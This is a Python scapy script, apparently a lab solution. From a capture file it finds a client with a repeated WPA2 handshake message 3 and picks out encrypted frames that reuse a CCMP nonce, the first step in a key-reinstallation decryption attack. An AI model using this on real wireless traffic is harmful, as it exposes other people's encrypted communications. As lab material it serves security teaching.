from scapy.all import rdpcap
from scapy.layers.dot11 import Dot11, Dot11CCMP
from scapy.layers.eap import EAPOL, EAPOL_KEY

pcap = rdpcap("capture-5.pcap")
message_3 = {}

for idx, pkt in enumerate(pcap):
    if pkt.haslayer(EAPOL):
        
        if pkt.haslayer(Dot11):
            dot11 = pkt[Dot11]
            eapol_k = pkt[EAPOL_KEY]
            
            # Identify message 3
            if dot11.FCfield == "from_DS" and eapol_k.install == 1:
                
                if dot11.addr1 not in message_3:
                    message_3[dot11.addr1] = []
                    message_3[dot11.addr1].append(idx)
                else:
                    message_3[dot11.addr1].append(idx)
            
            
def find_target_mac():            
    for addr in message_3:
        if len(message_3[addr]) > 1:
            return addr

target_mac = find_target_mac()

frames_by_pn = {}

for idx, pkt in enumerate(pcap):
    if not (pkt.haslayer(Dot11) and pkt.haslayer(Dot11CCMP)):
        continue
    
    dot11 = pkt[Dot11]
    dot11ccmp = pkt[Dot11CCMP]
    
    if dot11.type == 2 and bool(dot11.FCfield.protected):
        
        # Lab's Beware: not every pair of frames with the same PN is useful.
        if dot11.addr2 == target_mac and not bool(dot11.FCfield.retry):
            
            pn = (dot11ccmp.PN5, dot11ccmp.PN4, dot11ccmp.PN3, dot11ccmp.PN2, dot11ccmp.PN1, dot11ccmp.PN0)
            ciphertext = dot11ccmp.data[:-8]
            
            if pn not in frames_by_pn:
                frames_by_pn[pn] = []
                frames_by_pn[pn].append((idx, ciphertext))
            else:
                frames_by_pn[pn].append((idx, ciphertext))
                
pn_collisions = {}    

def get_form_dimension():
    with open("expense-form.txt", "rb") as f:
        content = f.read()
        return len(content)   

form_dim = get_form_dimension()         
                
for pn in frames_by_pn:
    if len(frames_by_pn[pn]) > 1:
        pn_collisions[pn] = frames_by_pn[pn]     

def get_pn_collision_with_form():
    
    for pn in pn_collisions:
        if len(pn_collisions[pn][0][1]) <= 60 or len(pn_collisions[pn][1][1]) <= 60:
            continue
        
        if len(pn_collisions[pn][0][1]) < form_dim + 48:
            continue
        
        return pn_collisions[pn][0][0], pn_collisions[pn][0][1], pn_collisions[pn][1][0], pn_collisions[pn][1][1]
    
idx_form, ct_form, idx_login, ct_login = get_pn_collision_with_form()
print(idx_form, ct_form, "\n\n", idx_login, ct_login)